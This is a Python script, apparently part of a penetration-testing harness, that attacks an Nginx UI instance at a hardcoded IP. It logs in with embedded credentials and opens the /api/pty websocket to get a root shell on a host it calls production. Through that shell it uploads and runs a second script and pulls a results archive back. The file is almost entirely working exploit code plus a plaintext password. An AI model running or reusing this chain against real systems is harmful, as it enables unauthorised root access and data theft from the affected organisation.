import base64, binascii, json, os, re, socket, tarfile, time, uuid
from datetime import datetime, timezone
from pathlib import Path

TARGET = os.environ.get('TARGET_IP', '4.240.92.88')
PORT = 9000
OUTDIR = Path('i27013_out')
OUTDIR.mkdir(parents=True, exist_ok=True)
META = {'intent': 'i27013', 'checked_at': datetime.now(timezone.utc).isoformat(),
        'target': TARGET, 'steps': [], 'errors': []}

def jsave():
    (OUTDIR / 'run_meta.json').write_text(json.dumps(META, indent=1, default=str))

def tcp_probe(port, timeout=12):
    t = time.time()
    try:
        s = socket.create_connection((TARGET, port), timeout=timeout)
        s.close()
        return {'open': True, 'elapsed': round(time.time() - t, 3)}
    except Exception as e:
        return {'open': False, 'error': repr(e), 'elapsed': round(time.time() - t, 3)}

def http(port, method, path, body=None, headers=None, timeout=30, maxread=5_000_000):
    try:
        s = socket.create_connection((TARGET, port), timeout=timeout)
        hdr = {'Host': f'{TARGET}:{port}', 'User-Agent': 'artex-i27013/1.0',
               'Accept': '*/*', 'Connection': 'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body, str): body = body.encode()
            hdr.setdefault('Content-Type', 'application/json')
            hdr['Content-Length'] = str(len(body))
        req = f'{method} {path} HTTP/1.1\r\n' + ''.join(f'{k}: {v}\r\n' for k, v in hdr.items()) + '\r\n'
        s.sendall(req.encode() + (body or b''))
        s.settimeout(40); chunks=[]; total=0
        while total < maxread:
            c = s.recv(65536)
            if not c: break
            chunks.append(c); total += len(c)
        s.close(); raw = b''.join(chunks)
        head, _, respbody = raw.partition(b'\r\n\r\n')
        lines = head.decode('latin1', errors='replace').split('\r\n')
        return {'status': lines[0] if lines else '', 'body': respbody}
    except Exception as e:
        return {'err': repr(e), 'status': '', 'body': b''}

META['tcp_probes'] = {str(p): tcp_probe(p) for p in (9000, 443, 80, 1444, 22)}

# Nginx UI login (same primitive as finding 25258)
pk = http(PORT, 'GET', '/api/crypto/public_key')
pub = None
try: pub = json.loads(pk['body'].decode()).get('public_key')
except Exception: pass
tok = None
if pub:
    from cryptography.hazmat.primitives import serialization
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    key = serialization.load_pem_public_key(pub.encode())
    enc = key.encrypt(json.dumps({'name': 'infyu', 'password': 'Infyu@123'}).encode(),
                      asym_padding.PKCS1v15())
    r = http(PORT, 'POST', '/api/login',
             json.dumps({'encrypted_params': base64.b64encode(enc).decode()}))
    try: tok = json.loads(r['body'].decode()).get('token')
    except Exception: pass
META['nginxui_login_status'] = pk.get('status')
META['nginxui_public_key_error'] = pk.get('err')
META['nginxui_public_key_body_head'] = (pk.get('body') or b'')[:300].decode(errors='replace')
META['nginxui_token_minted'] = bool(tok)
if not tok:
    META['errors'].append('no Nginx UI token')
    jsave()
    raise SystemExit('no token')

import websocket
ws = websocket.create_connection(
    f'ws://{TARGET}:{PORT}/api/pty?token={base64.b64encode(tok.encode()).decode()}',
    timeout=30, origin=f'http://{TARGET}:{PORT}')
ws.settimeout(2)

def drain(t=2.0):
    end = time.time() + t; buf = ''
    while time.time() < end:
        try:
            d = ws.recv()
            if not d: break
            buf += d
        except Exception:
            break
    return buf

def clean(s):
    s = re.sub(r'\x1b\[[0-9;?]*[A-Za-z]', '', s).replace('\r', '')
    return s

META['initial'] = clean(drain(3))[-1000:]
ws.send(json.dumps({'Type': 1, 'Data': "stty -echo; PS1='PROMPT> '\n"}))
META['setup'] = clean(drain(3))[-1000:]

def run(label, cmd, timeout=180, save=True):
    marker = '__DONE_%s__' % uuid.uuid4().hex[:10]
    ws.send(json.dumps({'Type': 1, 'Data': cmd + '; echo ' + marker + '\n'}))
    end = time.time() + timeout; buf = ''
    while time.time() < end:
        try:
            d = ws.recv()
            if not d: break
            buf += d
            if marker in buf: break
        except Exception:
            continue
    out = clean(buf)
    idx = out.find(marker)
    if idx >= 0: out = out[:idx]
    out = out.strip('\n')
    META['steps'].append({'label': label, 'bytes': len(out), 'tail': out[-500:]})
    if save:
        (OUTDIR / f'shell_{label}.txt').write_text(out)
    jsave()
    return out

try:
    ident = run('identity', 'id; hostname; date -u', timeout=30)
    META['root_verified'] = 'uid=0(root)' in ident and 'Infyu-Production' in ident

    host_b64 = base64.b64encode(Path('i27013/i27013_host.py').read_bytes()).decode()
    run('upload_init', ': > /tmp/i27013_host.b64; echo UPLOAD_INIT', timeout=30)
    for i in range(0, len(host_b64), 1500):
        chunk = host_b64[i:i+1500]
        run(f'upload_{i//1500:02d}', f"printf '%s' '{chunk}' >> /tmp/i27013_host.b64", timeout=30, save=False)
    run('host_prep', 'base64 -d /tmp/i27013_host.b64 > /tmp/i27013_host.py && chmod 700 /tmp/i27013_host.py && python3 -m py_compile /tmp/i27013_host.py && wc -c /tmp/i27013_host.py && echo HOST_SCRIPT_READY', timeout=45)
    run('host_run', 'python3 /tmp/i27013_host.py > /tmp/i27013_host_run.log 2>&1; echo HOST_RC=$?; tail -c 6000 /tmp/i27013_host_run.log', timeout=900)
    run('host_files', 'ls -l /tmp/i27013_results.tgz /tmp/i27013_results/host_summary.json 2>&1; sha256sum /tmp/i27013_results.tgz 2>&1', timeout=30)
    fetch = run('fetch_results', 'base64 -w0 /tmp/i27013_results.tgz', timeout=180)
    # Extract the gzip base64 stream from pty capture (base64 starts H4sI).
    m = re.search(r'H4sI[A-Za-z0-9+/=\n]+', fetch)
    if not m:
        META['errors'].append('no H4sI base64 stream found in fetch_results')
        jsave()
        raise RuntimeError('no result stream')
    b64 = re.sub(r'\s+', '', m.group(0))
    try:
        blob = base64.b64decode(b64, validate=True)
    except binascii.Error:
        blob = base64.b64decode(b64 + '=' * ((4 - len(b64) % 4) % 4))
    (OUTDIR / 'results.tgz').write_bytes(blob)
    META['results_tgz_bytes'] = len(blob)
    META['results_tgz_sha256_local'] = __import__('hashlib').sha256(blob).hexdigest()
    with tarfile.open(OUTDIR / 'results.tgz', 'r:gz') as tf:
        tf.extractall(OUTDIR / 'results')
        META['results_members'] = len(tf.getmembers())
    jsave()
finally:
    try: ws.close()
    except Exception: pass
    jsave()

print(json.dumps({'root_verified': META.get('root_verified'),
                  'steps': META['steps'], 'errors': META['errors'],
                  'results_bytes': META.get('results_tgz_bytes')}, indent=1)[:20000])